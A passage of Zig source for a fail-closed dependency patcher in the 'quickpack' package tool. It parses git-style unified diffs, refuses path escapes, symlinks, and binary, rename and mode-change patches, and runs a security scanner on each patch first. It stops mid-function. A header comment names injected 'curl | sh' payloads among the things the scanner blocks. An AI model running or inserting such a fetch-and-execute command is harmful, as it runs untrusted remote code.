//! Pure-Zig, fail-closed dependency patcher for `quickpack` (`qpk`).
//!
//! Supports:
//! - Standard unified diff `.patch` files (`--- a/path`, `+++ b/path`, `@@ -l,c +l,c @@` hunks),
//!   including file modification, file creation (`--- /dev/null`), and file deletion (`+++ /dev/null`),
//!   with strict context matching and ZERO external shell/patch(1) invocation.
//! - Explicit file overlay replacements (`replace: <rel_path>`).
//!
//! Patch model (strict `git apply -p1` subset; one line model, one walker):
//! - A line is its bytes up to and including `\n`; `\r` is kept. The parser adds `\n` to every
//!   body line; only a `\ ...` marker removes it from the line before it.
//! - `applyHunks(old_bytes, hunks) -> new_bytes` is the only walker; create, modify and delete all
//!   go through it. The tree after a patch is the one strict `git apply -p1` makes, or qpk refuses
//!   and changes nothing (plan then write).
//! - Every refusal carries a rule id (R1..R9) and the patch line number.
//!
//! Strict security invariants (fail-closed):
//! - Rejects `..`, leading `/`, `\`, `:`, NUL/control chars, `.git` paths, and symlink/FIFO escapes
//!   (all target reads, writes, deletes, and parent-dir cleanup run through `fsopen` handles below `pkg_dir`).
//! - Runs the paranoid static security scanner (`scanner.scanPath`) on every patch/overlay file
//!   BEFORE applying it (blocking HIGH findings such as injected `curl | sh` payloads).
//! - Returns the exact SHA-256 of each applied patch file for deterministic `quickpack.lock` locking.

const std = @import("std");
const fsopen = @import("fsopen");
const manifest = @import("manifest.zig");
const patchsrc = @import("patchsrc.zig");
const scanner = @import("scanner.zig");

const Allocator = std.mem.Allocator;

const c_sys = struct {
    extern "c" fn unlinkat(dirfd: fsopen.Fd, path: [*:0]const u8, flags: c_int) c_int;
};

pub const PatchError = error{
    InvalidPatchPath,
    InvalidPatchFormat,
    PatchTargetEscape,
    PatchContextMismatch,
    PatchSecurityScanFailed,
    TooLarge,
    IoFailed,
    OutOfMemory,
};

const MAX_TARGET_BYTES: usize = 32 * 1024 * 1024;
const MAX_TOTAL_PLANNED_BYTES: usize = 64 * 1024 * 1024;
const MIN_MARKER_BYTES: usize = 12;

/// Rule id, patch line number and human-readable message for the last refusal.
pub const Diagnostic = struct {
    rule_buf: [8]u8 = @splat(0),
    rule_len: usize = 0,
    line: usize = 0,
    msg_buf: [256]u8 = undefined,
    msg_len: usize = 0,

    pub fn ruleId(self: *const Diagnostic) []const u8 {
        return self.rule_buf[0..self.rule_len];
    }

    pub fn message(self: *const Diagnostic) []const u8 {
        return self.msg_buf[0..self.msg_len];
    }

    fn set(self: *Diagnostic, rule: []const u8, line: usize, comptime fmt: []const u8, args: anytype) void {
        const rn = @min(rule.len, self.rule_buf.len);
        @memcpy(self.rule_buf[0..rn], rule[0..rn]);
        self.rule_len = rn;
        self.line = line;
        const text = std.fmt.bufPrint(&self.msg_buf, fmt, args) catch blk: {
            const fallback = "patch refused";
            @memcpy(self.msg_buf[0..fallback.len], fallback);
            break :blk self.msg_buf[0..fallback.len];
        };
        self.msg_len = text.len;
    }

    fn print(self: *const Diagnostic) void {
        if (self.msg_len == 0 and self.rule_len == 0) return;
        std.debug.print("qpk: patch error [{s}] line {d}: {s}\n", .{ self.ruleId(), self.line, self.message() });
    }
};

fn mapFsTargetErr(err: fsopen.Error) PatchError {
    return switch (err) {
        fsopen.Error.OutOfMemory => PatchError.OutOfMemory,
        fsopen.Error.TooLarge => PatchError.TooLarge,
        fsopen.Error.IsSymlink,
        fsopen.Error.PathEscape,
        fsopen.Error.NotRegular,
        fsopen.Error.NotDir,
        => PatchError.PatchTargetEscape,
        else => PatchError.IoFailed,
    };
}

fn mapDiagErr(err: PatchError, diag: *Diagnostic, line: usize) PatchError {
    if (diag.rule_len == 0) {
        switch (err) {
            PatchError.PatchTargetEscape => diag.set("R7", line, "target path is a symlink, special file, or escapes the package directory", .{}),
            PatchError.TooLarge => diag.set("R9", line, "target file or planned write exceeds size limit", .{}),
            PatchError.IoFailed => diag.set("R9", line, "filesystem I/O failed while accessing patch target", .{}),
            PatchError.OutOfMemory => diag.set("R9", line, "out of memory while applying patch", .{}),
            else => {},
        }
    }
    return err;
}

/// Validates a target path inside a patched package directory (no `..`, leading `/`, `\`, `:`, NUL, or `.git`).
pub fn isSafePatchTargetRel(rel: []const u8) bool {
    return manifest.isSafeSubdir(rel);
}

fn openPkgRootDir(allocator: Allocator, pkg_dir: []const u8) PatchError!fsopen.Dir {
    const clean_root = std.mem.trimEnd(u8, pkg_dir, "/");
    if (clean_root.len == 0) return PatchError.IoFailed;
    return fsopen.openDir(allocator, fsopen.CWD, clean_root, .{ .source = .typed, .max_bytes = 0 }) catch |err| switch (err) {
        fsopen.Error.OutOfMemory => PatchError.OutOfMemory,
        else => PatchError.PatchTargetEscape,
    };
}

/// Verifies every existing component along `<pkg_root>/<rel_path>` has no symlinks and
/// every existing parent component is a real directory.
fn validateTargetContainedInDir(allocator: Allocator, pkg_root_fd: fsopen.Fd, rel_path: []const u8) PatchError!void {
    if (!isSafePatchTargetRel(rel_path)) return PatchError.PatchTargetEscape;

    var cur_fd: fsopen.Fd = pkg_root_fd;
    var owns_cur = false;
    defer if (owns_cur) {
        _ = std.c.close(cur_fd);
    };

    var it = std.mem.splitScalar(u8, rel_path, '/');
    while (it.next()) |seg| {
        const is_leaf = (it.peek() == null);
        const st = fsopen.statNoFollow(allocator, cur_fd, seg) catch |err| switch (err) {
            fsopen.Error.NotFound => return,
            fsopen.Error.OutOfMemory => return PatchError.OutOfMemory,
            else => return PatchError.PatchTargetEscape,
        };
        if (st.kind == .symlink) return PatchError.PatchTargetEscape;
        if (is_leaf) return;
        if (st.kind != .directory) return PatchError.PatchTargetEscape;
        const next_dir = fsopen.openDirBeneath(allocator, cur_fd, seg) catch |err| return mapFsTargetErr(err);
        if (owns_cur) _ = std.c.close(cur_fd);
        cur_fd = next_dir.fd;
        owns_cur = true;
    }
}

/// Verifies every existing component along `<pkg_dir>/<rel_path>` has no symlinks and stays strictly
/// inside `pkg_dir` using no-follow `fsopen` directory handles.
pub fn validateTargetContained(allocator: Allocator, pkg_dir: []const u8, rel_path: []const u8) PatchError!void {
    if (!isSafePatchTargetRel(rel_path)) return PatchError.PatchTargetEscape;
    var pkg_root = try openPkgRootDir(allocator, pkg_dir);
    defer pkg_root.close();
    try validateTargetContainedInDir(allocator, pkg_root.fd, rel_path);
}

fn scanPatchFileParanoid(allocator: Allocator, patch_path: []const u8, patch_bytes: []const u8, dep_name: []const u8) PatchError!void {
    var rep = scanner.scanBytes(allocator, patch_path, patch_bytes) catch |err| switch (err) {
        error.OutOfMemory => return PatchError.OutOfMemory,
        else => return PatchError.PatchSecurityScanFailed,
    };
    defer rep.deinit();

    if (rep.high_count > 0) {
        for (rep.findings.items) |f| {
            if (f.severity == .high) {
                std.debug.print("qpk: [PATCH HIGH] {s}:{d} ({s}): {s}\n", .{ f.path, f.line, f.rule, f.detail });
            }
        }
        std.debug.print("qpk: paranoid security scan blocked patch '{s}' for '{s}' ({d} HIGH finding(s))\n", .{
            patch_path,
            dep_name,
            rep.high_count,
        });
        return PatchError.PatchSecurityScanFailed;
    }
}

// ── Patch model ─────────────────────────────────────────────────────────────────────────────

pub const HunkLineKind = enum { ctx, del, add };

pub const HunkLine = struct {
    kind: HunkLineKind,
    /// Bytes up to and including `\n` (or without `\n` when a marker followed it).
    bytes: []const u8,
};

pub const Hunk = struct {
    old_start: usize,
    old_count: usize,
    new_start: usize,
    new_count: usize,
    header_line: usize = 0,
    lines: []const HunkLine,
};

const PatchLine = struct {
    bytes: []const u8,
    no: usize,
};

fn splitPatchLines(allocator: Allocator, text: []const u8) Allocator.Error![]PatchLine {
    var out: std.ArrayListUnmanaged(PatchLine) = .empty;
    errdefer out.deinit(allocator);
    var start: usize = 0;
    var no: usize = 1;
    var i: usize = 0;
    while (i < text.len) : (i += 1) {
        if (text[i] == '\n') {
            try out.append(allocator, .{ .bytes = text[start .. i + 1], .no = no });
            start = i + 1;
            no += 1;
        }
    }
    if (start < text.len) {
        try out.append(allocator, .{ .bytes = text[start..], .no = no });
    }
    return out.toOwnedSlice(allocator);
}

fn headerContent(line: []const u8) []const u8 {
    var s = line;
    if (s.len > 0 and s[s.len - 1] == '\n') s = s[0 .. s.len - 1];
    if (s.len > 0 and s[s.len - 1] == '\r') s = s[0 .. s.len - 1];
    return s;
}

fn startsWith(s: []const u8, prefix: []const u8) bool {
    return std.mem.startsWith(u8, s, prefix);
}

fn isBlankLine(bytes: []const u8) bool {
    return bytes.len == 1 and bytes[0] == '\n';
}

fn isMailSignature(bytes: []const u8) bool {
    const c = headerContent(bytes);
    return std.mem.eql(u8, c, "-- ");
}

fn parseRangePair(raw: []const u8) ?struct { start: usize, count: usize } {
    if (std.mem.indexOfScalar(u8, raw, ',')) |comma| {
        const st = std.fmt.parseInt(usize, raw[0..comma], 10) catch return null;
        const ct = std.fmt.parseInt(usize, raw[comma + 1 ..], 10) catch return null;
        return .{ .start = st, .count = ct };
    }
    const st = std.fmt.parseInt(usize, raw, 10) catch return null;
    return .{ .start = st, .count = 1 };
}

fn parseHunkHeader(line: []const u8) ?Hunk {
    const c = headerContent(line);
    if (!startsWith(c, "@@ -")) return null;
    const after_minus = c["@@ -".len..];
    const sp1 = std.mem.indexOfScalar(u8, after_minus, ' ') orelse return null;
    const old_pair = parseRangePair(after_minus[0..sp1]) orelse return null;

    const rest1 = after_minus[sp1 + 1 ..];
    if (!startsWith(rest1, "+")) return null;
    const after_plus = rest1[1..];
    const sp2 = std.mem.indexOfScalar(u8, after_plus, ' ') orelse return null;
    const new_pair = parseRangePair(after_plus[0..sp2]) orelse return null;

    const rest2 = after_plus[sp2 + 1 ..];
    if (!startsWith(rest2, "@@")) return null;

    return .{
        .old_start = old_pair.start,
        .old_count = old_pair.count,
        .new_start = new_pair.start,
        .new_count = new_pair.count,
        .lines = &.{},
    };
}

fn startsWithDiffHeader(line: []const u8, prefix: []const u8) bool {
    return startsWith(line, prefix);
}

fn stripTrailingNl(bytes: []const u8) []const u8 {
    if (bytes.len > 0 and bytes[bytes.len - 1] == '\n') return bytes[0 .. bytes.len - 1];
    return bytes;
}

const SectionOp = enum { create, modify, delete };

const FileSection = struct {
    path: []u8,
    op: SectionOp,
    hunks: []Hunk,
    header_line: usize,
};

fn freeSections(allocator: Allocator, sections: []const FileSection) void {
    for (sections) |sec| {
        allocator.free(sec.path);
        for (sec.hunks) |h| {
            if (h.lines.len > 0) allocator.free(h.lines);
        }
        if (sec.hunks.len > 0) allocator.free(sec.hunks);
    }
}

/// Parses a traditional `---`/`+++` path. Cuts at the first tab (git's timestamp separator),
/// strips a single trailing `\r`, and refuses any remaining leading/trailing whitespace (R7),
/// path escapes, C-quoted paths, or non-`a/`/`b/` prefixes.
fn parseHeaderPath(allocator: Allocator, raw_in: []const u8, diag: *Diagnostic, line_no: usize) PatchError!?[]u8 {
    var s = headerContent(raw_in);
    if (std.mem.indexOfScalar(u8, s, '\t')) |tab| s = s[0..tab];
    if (s.len > 0 and s[s.len - 1] == '\r') s = s[0 .. s.len - 1];
    if (s.len == 0) {
        diag.set("R7", line_no, "empty path in diff header; generate with git diff", .{});
        return PatchError.InvalidPatchFormat;
    }
    if (s[0] == ' ' or s[0] == '\t' or s[s.len - 1] == ' ' or s[s.len - 1] == '\t') {
        diag.set("R7", line_no, "path in diff header has leading or trailing whitespace", .{});
        return PatchError.InvalidPatchFormat;
    }
    if (std.mem.eql(u8, s, "/dev/null")) return null;
    if (s[0] == '"' or s[s.len - 1] == '"') {
        diag.set("R7", line_no, "C-quoted paths are not supported; use git -c core.quotePath=false diff", .{});
        return PatchError.InvalidPatchFormat;
    }
    var candidate: []const u8 = s;
    var had_prefix = false;
    if (startsWith(s, "a/") or startsWith(s, "b/")) {
        candidate = s[2..];
        had_prefix = true;
    }
    if (!isSafePatchTargetRel(candidate)) {
        diag.set("R7", line_no, "patch path escapes the package directory", .{});
        return PatchError.PatchTargetEscape;
    }
    if (!had_prefix) {
        diag.set("R7", line_no, "paths need a/ and b/ prefixes; generate with git -c diff.noprefix=false -c diff.mnemonicPrefix=false diff", .{});
        return PatchError.InvalidPatchFormat;
    }
    if (candidate.len == 0) {
        diag.set("R7", line_no, "empty path after a/ or b/ prefix", .{});
        return PatchError.InvalidPatchFormat;
    }
    return try allocator.dupe(u8, candidate);
}

const GitNames = struct { old: []const u8, new: []const u8 };

fn parseDiffGitNames(line: []const u8, diag: *Diagnostic, line_no: usize) PatchError!GitNames {
    const c = headerContent(line);
    const raw = c["diff --git ".len..];
    if (raw.len == 0) {
        diag.set("R7", line_no, "empty diff --git line", .{});
        return PatchError.InvalidPatchFormat;
    }
    if (raw[0] == '"' or raw[raw.len - 1] == '"') {
        diag.set("R7", line_no, "C-quoted paths are not supported; use git -c core.quotePath=false diff", .{});
        return PatchError.InvalidPatchFormat;
    }
    var chosen: ?GitNames = null;
    var fallback: ?GitNames = null;
    var p: usize = 0;
    while (p < raw.len) : (p += 1) {
        if (raw[p] != ' ') continue;
        const left = raw[0..p];
        const right = raw[p + 1 ..];
        if (!startsWith(left, "a/") or !startsWith(right, "b/")) continue;
        if (fallback == null) fallback = .{ .old = left[2..], .new = right[2..] };
        if (std.mem.eql(u8, left[2..], right[2..])) {
            chosen = .{ .old = left[2..], .new = right[2..] };
            break;
        }
    }
    const names = chosen orelse fallback orelse {
        diag.set("R7", line_no, "diff --git names need a/ and b/ prefixes; generate with git -c diff.mnemonicPrefix=false diff", .{});
        return PatchError.InvalidPatchFormat;
    };
    if (names.old.len == 0 or names.new.len == 0) {
        diag.set("R7", line_no, "empty path in diff --git line", .{});
        return PatchError.InvalidPatchFormat;
    }
    if (!isSafePatchTargetRel(names.old) or !isSafePatchTargetRel(names.new)) {
        diag.set("R7", line_no, "patch path escapes the package directory", .{});
        return PatchError.PatchTargetEscape;
    }
    return names;
}

const Parser = struct {
    allocator: Allocator,
    lines: []PatchLine,
    i: usize = 0,
    diag: *Diagnostic,
    sections: std.ArrayListUnmanaged(FileSection) = .empty,
    old_locked: bool = false,
    new_locked: bool = false,

    fn fail(self: *Parser, err: PatchError, rule: []const u8, line: usize, comptime fmt: []const u8, args: anytype) PatchError {
        self.diag.set(rule, line, fmt, args);
        return err;
    }

    fn lineNo(self: *const Parser, idx: usize) usize {
        if (idx < self.lines.len) return self.lines[idx].no;
        if (self.lines.len > 0) return self.lines[self.lines.len - 1].no;
        return 1;
    }

    fn parse(self: *Parser) PatchError!void {
        while (self.i < self.lines.len) {
            const ln = self.lines[self.i];
            if (startsWithDiffHeader(ln.bytes, "diff --git ")) {
                try self.parseGitSection();
                continue;
            }
            if (startsWithDiffHeader(ln.bytes, "--- ")) {
                try self.parseTraditionalSection();
                continue;
            }
            if (startsWith(ln.bytes, "@@")) {
                return self.fail(PatchError.InvalidPatchFormat, "R6", ln.no, "hunk header outside a file section; add a complete diff header", .{});
            }
            // Text outside a section is ignored (mail headers, diffstat, signatures, etc.).
            self.i += 1;
        }
    }

    fn afterHunk(self: *Parser) PatchError!bool {
        if (self.i >= self.lines.len) return false;
        const ln = self.lines[self.i];
        // 1. `--- ` followed by `+++ `: the next section.
        if (startsWith(ln.bytes, "--- ") and self.i + 1 < self.lines.len and startsWith(self.lines[self.i + 1].bytes, "+++ ")) {
            return false;
        }
        // 2. `diff --git `: the next section.
        if (startsWith(ln.bytes, "diff --git ")) return false;
        // 3. Exactly `-- `: the mail signature; back to "outside a section".
        if (isMailSignature(ln.bytes)) return false;
        // 4. `@@ `: the next hunk of this file (only on the line right after a complete hunk).
        if (startsWith(ln.bytes, "@@ ")) return true;
        // 5. A blank line ends the section. A later `@@` before the next header is an error (caught outside).
        if (isBlankLine(ln.bytes)) return false;
        // 6. Any other line that starts with ` `, `+`, `-` or `\`: error.
        if (ln.bytes.len > 0) {
            const ch = ln.bytes[0];
            if (ch == ' ' or ch == '+' or ch == '-' or ch == '\\') {
                return self.fail(PatchError.InvalidPatchFormat, "R6", ln.no, "hunk-like line right after a complete hunk; regenerate the patch with git diff", .{});
            }
        }
        // 7. Any other line: the section ends; text up to the next header is ignored.
        return false;
    }

    fn applyMarker(self: *Parser, hlines: *std.ArrayListUnmanaged(HunkLine), last_kind: *?HunkLineKind, marker_no: usize) PatchError!void {
        const ln_no = if (self.i < self.lines.len) self.lines[self.i].no else marker_no;
        const ln = self.lines[self.i];
        if (last_kind.* == null or hlines.items.len == 0) {
            return self.fail(PatchError.InvalidPatchFormat, "R4", ln_no, "no-newline marker does not follow a hunk body line", .{});
        }
        if (ln.bytes.len < MIN_MARKER_BYTES) {
            return self.fail(PatchError.InvalidPatchFormat, "R4", ln_no, "no-newline marker is shorter than 12 bytes", .{});
        }
        const last = &hlines.items[hlines.items.len - 1];
        last.bytes = stripTrailingNl(last.bytes);
        const kind = last_kind.*.?;
        if (kind == .ctx or kind == .add) self.new_locked = true;
        if (kind == .ctx or kind == .del) self.old_locked = true;
        self.i += 1;
    }

    fn parseOneHunk(self: *Parser) PatchError!Hunk {
        const hdr_ln = self.lines[self.i];
        const hdr = parseHunkHeader(hdr_ln.bytes) orelse {
            return self.fail(PatchError.InvalidPatchFormat, "R6", hdr_ln.no, "malformed hunk header; expected '@@ -l[,c] +l[,c] @@'", .{});
        };
        self.i += 1;

        var hlines: std.ArrayListUnmanaged(HunkLine) = .empty;
        errdefer hlines.deinit(self.allocator);
        self.old_locked = false;
        self.new_locked = false;
        var old_seen: usize = 0;
        var new_seen: usize = 0;
        var last_kind: ?HunkLineKind = null;
        var last_was_marker = false;

        while (old_seen < hdr.old_count or new_seen < hdr.new_count) {
            if (self.i >= self.lines.len) {
                return self.fail(PatchError.InvalidPatchFormat, "R4", hdr_ln.no, "truncated hunk: end of input before the header counts are met", .{});
            }
            const ln = self.lines[self.i];
            if (startsWith(ln.bytes, "\\ ")) {
                if (last_was_marker) {
                    return self.fail(PatchError.InvalidPatchFormat, "R4", ln.no, "no-newline marker does not follow a hunk body line", .{});
                }
                try self.applyMarker(&hlines, &last_kind, ln.no);
                last_was_marker = true;
                continue;
            }
            const kind: HunkLineKind = if (isBlankLine(ln.bytes))
                .ctx
            else if (std.mem.eql(u8, ln.bytes, "\r\n"))
                return self.fail(PatchError.InvalidPatchFormat, "R6", ln.no, "lone CR line in hunk body", .{})
            else if (ln.bytes[0] == ' ')
                .ctx
            else if (ln.bytes[0] == '-')
                .del
            else if (ln.bytes[0] == '+')
                .add
            else if (ln.bytes[0] == '\\')
                return self.fail(PatchError.InvalidPatchFormat, "R4", ln.no, "invalid no-newline marker; a marker starts with '\\ ' and has 12 or more bytes", .{})
            else
                return self.fail(PatchError.InvalidPatchFormat, "R6", ln.no, "invalid hunk body line; expected ' ', '+', '-', or a marker", .{});

            const bytes: []const u8 = if (isBlankLine(ln.bytes)) "\n" else ln.bytes[1..];
            if (bytes.len == 0 or bytes[bytes.len - 1] != '\n') {
                return self.fail(PatchError.InvalidPatchFormat, "R4", ln.no, "patch body line at end of input without newline; regenerate the patch or add the trailing newline", .{});
            }
            switch (kind) {
                .ctx => {
                    if (self.old_locked or self.new_locked) {
                        return self.fail(PatchError.InvalidPatchFormat, "R4", ln.no, "hunk line follows a no-newline marker on the same side", .{});
                    }
                    old_seen += 1;
                    new_seen += 1;
                },
                .del => {
                    if (self.old_locked) {
                        return self.fail(PatchError.InvalidPatchFormat, "R4", ln.no, "hunk line follows a no-newline marker on the same side", .{});
                    }
                    old_seen += 1;
                },
                .add => {
                    if (self.new_locked) {
                        return self.fail(PatchError.InvalidPatchFormat, "R4", ln.no, "hunk line follows a no-newline marker on the same side", .{});
                    }
                    new_seen += 1;
                },
            }
            if (old_seen > hdr.old_count or new_seen > hdr.new_count) {
                return self.fail(PatchError.InvalidPatchFormat, "R6", ln.no, "hunk body has more lines than its header counts", .{});
            }
            try hlines.append(self.allocator, .{ .kind = kind, .bytes = bytes });
            last_kind = kind;
            last_was_marker = false;
            self.i += 1;
        }

        // A marker may follow the last body line once the counts are met.
        if (self.i < self.lines.len and startsWith(self.lines[self.i].bytes, "\\ ")) {
            if (last_was_marker) {
                return self.fail(PatchError.InvalidPatchFormat, "R4", self.lines[self.i].no, "no-newline marker does not follow a hunk body line", .{});
            }
            try self.applyMarker(&hlines, &last_kind, self.lines[self.i].no);
        }

        var h = hdr;
        h.header_line = hdr_ln.no;
        h.lines = try hlines.toOwnedSlice(self.allocator);
        return h;
    }

    fn parseHunks(self: *Parser, header_line: usize) PatchError![]Hunk {
        var hunks: std.ArrayListUnmanaged(Hunk) = .empty;
        errdefer {
            for (hunks.items) |h| {
                if (h.lines.len > 0) self.allocator.free(h.lines);
            }
            hunks.deinit(self.allocator);
        }
        while (self.i < self.lines.len and startsWith(self.lines[self.i].bytes, "@@ ")) {
            const h = try self.parseOneHunk();
            hunks.append(self.allocator, h) catch {
                if (h.lines.len > 0) self.allocator.free(h.lines);
                return PatchError.OutOfMemory;
            };
            const more = try self.afterHunk();
            if (!more) break;
        }
        if (hunks.items.len == 0) {
            return self.fail(PatchError.InvalidPatchFormat, "R8", header_line, "file section has no hunks; use a git diff with changes or a header-only empty-file create/delete", .{});
        }
        return hunks.toOwnedSlice(self.allocator);
    }

    fn addSection(self: *Parser, path: []u8, op: SectionOp, hunks: []Hunk, header_line: usize) error{OutOfMemory}!void {
        try self.sections.append(self.allocator, .{ .path = path, .op = op, .hunks = hunks, .header_line = header_line });
    }

    fn parseTraditionalSection(self: *Parser) PatchError!void {
        const old_ln = self.lines[self.i];
        self.i += 1;
        if (self.i >= self.lines.len or !startsWith(self.lines[self.i].bytes, "+++ ")) {
            return self.fail(PatchError.InvalidPatchFormat, "R6", old_ln.no, "missing +++ line after ---", .{});
        }
        const new_ln = self.lines[self.i];
        self.i += 1;

        const old_path = try parseHeaderPath(self.allocator, old_ln.bytes["--- ".len..], self.diag, old_ln.no);
        const new_path = parseHeaderPath(self.allocator, new_ln.bytes["+++ ".len..], self.diag, new_ln.no) catch |err| {
            if (old_path) |p| self.allocator.free(p);
            return err;
        };

        var op: SectionOp = .modify;
        var path: []u8 = undefined;
        if (old_path == null and new_path == null) {
            return self.fail(PatchError.InvalidPatchFormat, "R7", old_ln.no, "both --- and +++ are /dev/null", .{});
        } else if (old_path == null) {
            op = .create;
            path = new_path.?;
        } else if (new_path == null) {
            op = .delete;
            path = old_path.?;
        } else {
            if (!std.mem.eql(u8, old_path.?, new_path.?)) {
                self.allocator.free(old_path.?);
                self.allocator.free(new_path.?);
                return self.fail(PatchError.InvalidPatchFormat, "R7", new_ln.no, "old and new paths differ; rename and copy patches are not supported", .{});
            }
            op = .modify;
            self.allocator.free(old_path.?);
            path = new_path.?;
        }

        const hunks = self.parseHunks(old_ln.no) catch |err| {
            self.allocator.free(path);
            return err;
        };
        self.addSection(path, op, hunks, old_ln.no) catch |err| switch (err) {
            error.OutOfMemory => {
                self.allocator.free(path);
                for (hunks) |h| if (h.lines.len > 0) self.allocator.free(h.lines);
                if (hunks.len > 0) self.allocator.free(hunks);
                return PatchError.OutOfMemory;
            },
        };
    }

    fn finalizeHeaderOnly(self: *Parser, names: GitNames, header_line: usize, has_new: bool, has_deleted: bool) PatchError!void {
        if (has_new and has_deleted) {
            return self.fail(PatchError.InvalidPatchFormat, "R8", header_line, "section has both new file mode and deleted file mode", .{});
        }
        if (!has_new and !has_deleted) {
            return self.fail(PatchError.InvalidPatchFormat, "R8", header_line, "header-only section has no new file mode or deleted file mode", .{});
        }
        if (!std.mem.eql(u8, names.old, names.new)) {
            return self.fail(PatchError.InvalidPatchFormat, "R7", header_line, "rename and copy patches are not supported", .{});
        }
        const path = try self.allocator.dupe(u8, names.old);
        errdefer self.allocator.free(path);
        if (has_new) {
            try self.addSection(path, .create, &.{}, header_line);
        } else {
            try self.addSection(path, .delete, &.{}, header_line);
        }
    }

    fn parseGitSection(self: *Parser) PatchError!void {
        const dg_ln = self.lines[self.i];
        const names = try parseDiffGitNames(dg_ln.bytes, self.diag, dg_ln.no);
        self.i += 1;
        var has_new = false;
        var has_deleted = false;
        while (self.i < self.lines.len) {
            const ln = self.lines[self.i];
            if (startsWith(ln.bytes, "new file mode ")) {
                const mode = std.mem.trim(u8, headerContent(ln.bytes)["new file mode ".len..], " \t");
                if (!std.mem.eql(u8, mode, "100644")) {
                    return self.fail(PatchError.InvalidPatchFormat, "R8", ln.no, "new file mode {s} is not supported; only 100644 is accepted", .{mode});
                }
                has_new = true;
                self.i += 1;
                continue;
            }
            if (startsWith(ln.bytes, "deleted file mode ")) {
                const mode = std.mem.trim(u8, headerContent(ln.bytes)["deleted file mode ".len..], " \t");
                if (!std.mem.eql(u8, mode, "100644") and !std.mem.eql(u8, mode, "100755")) {
                    return self.fail(PatchError.InvalidPatchFormat, "R8", ln.no, "deleted file mode {s} is not supported", .{mode});
                }
                has_deleted = true;
                self.i += 1;
                continue;
            }
            if (startsWith(ln.bytes, "old mode ") or startsWith(ln.bytes, "new mode ")) {
                return self.fail(PatchError.InvalidPatchFormat, "R8", ln.no, "mode changes are not supported; remove the mode change or split the patch", .{});
            }
            if (startsWith(ln.bytes, "rename from ") or startsWith(ln.bytes, "rename to ")) {
                return self.fail(PatchError.InvalidPatchFormat, "R8", ln.no, "rename patches are not supported; regenerate without -M", .{});
            }
            if (startsWith(ln.bytes, "copy from ") or startsWith(ln.bytes, "copy to ")) {
                return self.fail(PatchError.InvalidPatchFormat, "R8", ln.no, "copy patches are not supported; regenerate without -C", .{});
            }
            if (startsWith(ln.bytes, "similarity index ") or startsWith(ln.bytes, "dissimilarity index ")) {
                return self.fail(PatchError.InvalidPatchFormat, "R8", ln.no, "rename and copy patches are not supported; regenerate without -M or -C", .{});
            }
            if (startsWith(ln.bytes, "index ")) {
                self.i += 1;
                continue;
            }
            if (startsWith(ln.bytes, "Binary files ") or startsWith(ln.bytes, "GIT binary patch")) {
                return self.fail(PatchError.InvalidPatchFormat, "R8", ln.no, "binary patches are not supported", .{});
            }
            if (startsWith(ln.bytes, "literal ") or startsWith(ln.bytes, "delta ")) {
                return self.fail(PatchError.InvalidPatchFormat, "R8", ln.no, "binary patches are not supported", .{});
            }
            if (startsWith(ln.bytes, "diff --git ")) {
                try self.finalizeHeaderOnly(names, dg_ln.no, has_new, has_deleted);
                return;
            }
            if (startsWith(ln.bytes, "--- ")) {
                if (self.i + 1 >= self.lines.len or !startsWith(self.lines[self.i + 1].bytes, "+++ ")) {
                    return self.fail(PatchError.InvalidPatchFormat, "R6", ln.no, "missing +++ line after ---", .{});
                }
                const old_ln = ln;
                const new_ln = self.lines[self.i + 1];
                self.i += 2;
                const old_path = try parseHeaderPath(self.allocator, old_ln.bytes["--- ".len..], self.diag, old_ln.no);
                const new_path = parseHeaderPath(self.allocator, new_ln.bytes["+++ ".len..], self.diag, new_ln.no) catch |err| {
                    if (old_path) |p| self.allocator.free(p);
                    return err;
                };

                if (old_path == null and new_path == null) {
                    return self.fail(PatchError.InvalidPatchFormat, "R7", old_ln.no, "both --- and +++ are /dev/null", .{});
                }
                if (has_new and old_path != null) {
                    if (new_path) |p| self.allocator.free(p);
                    self.allocator.free(old_path.?);
                    return self.fail(PatchError.InvalidPatchFormat, "R8", old_ln.no, "new file mode section has a non-null old path", .{});
                }
                if (has_deleted and new_path != null) {
                    if (old_path) |p| self.allocator.free(p);
                    self.allocator.free(new_path.?);
                    return self.fail(PatchError.InvalidPatchFormat, "R8", new_ln.no, "deleted file mode section has a non-null new path", .{});
                }
                if (old_path) |op| {
                    if (!std.mem.eql(u8, op, names.old)) {
                        if (new_path) |p| self.allocator.free(p);
                        self.allocator.free(op);
                        return self.fail(PatchError.InvalidPatchFormat, "R7", old_ln.no, "--- path does not match the diff --git name", .{});
                    }
                }
                if (new_path) |np| {
                    if (!std.mem.eql(u8, np, names.new)) {
                        if (old_path) |p| self.allocator.free(p);
                        self.allocator.free(np);
                        return self.fail(PatchError.InvalidPatchFormat, "R7", new_ln.no, "+++ path does not match the diff --git name", .{});
                    }
                }
                var op: SectionOp = .modify;
                var path: []u8 = undefined;
                if (old_path == null) {
                    op = .create;
                    path = new_path.?;
                } else if (new_path == null) {
                    op = .delete;
                    path = old_path.?;
                } else {
                    if (!std.mem.eql(u8, old_path.?, new_path.?)) {
                        self.allocator.free(old_path.?);
                        self.allocator.free(new_path.?);
                        return self.fail(PatchError.InvalidPatchFormat, "R7", new_ln.no, "old and new paths differ; rename and copy patches are not supported", .{});
                    }
                    op = .modify;
                    self.allocator.free(old_path.?);
                    path = new_path.?;
                }

                const hunks = self.parseHunks(old_ln.no) catch |err| {
                    self.allocator.free(path);
                    return err;
                };
                self.addSection(path, op, hunks, old_ln.no) catch |err| switch (err) {
                    error.OutOfMemory => {
                        self.allocator.free(path);
                        for (hunks) |h| if (h.lines.len > 0) self.allocator.free(h.lines);
                        if (hunks.len > 0) self.allocator.free(hunks);
                        return PatchError.OutOfMemory;
                    },
                };
                return;
            }
            return self.fail(PatchError.InvalidPatchFormat, "R6", ln.no, "unknown line in diff --git header block", .{});
        }
        try self.finalizeHeaderOnly(names, dg_ln.no, has_new, has_deleted);
    }
};

// ── The one walker ──────────────────────────────────────────────────────────────────────────

fn splitLinesKeep(allocator: Allocator, bytes: []const u8) Allocator.Error![]const []const u8 {
    var out: std.ArrayListUnmanaged([]const u8) = .empty;
    errdefer out.deinit(allocator);
    if (bytes.len == 0) return out.toOwnedSlice(allocator);
    var start: usize = 0;
    var i: usize = 0;
    while (i < bytes.len) : (i += 1) {
        if (bytes[i] == '\n') {
            try out.append(allocator, bytes[start .. i + 1]);
            start = i + 1;
        }
    }
    if (start < bytes.len) try out.append(allocator, bytes[start..]);
    return out.toOwnedSlice(allocator);
}

fn walkFail(err: PatchError, diag: *Diagnostic, rule: []const u8, line: usize, comptime fmt: []const u8, args: anytype) PatchError {
    diag.set(rule, line, fmt, args);
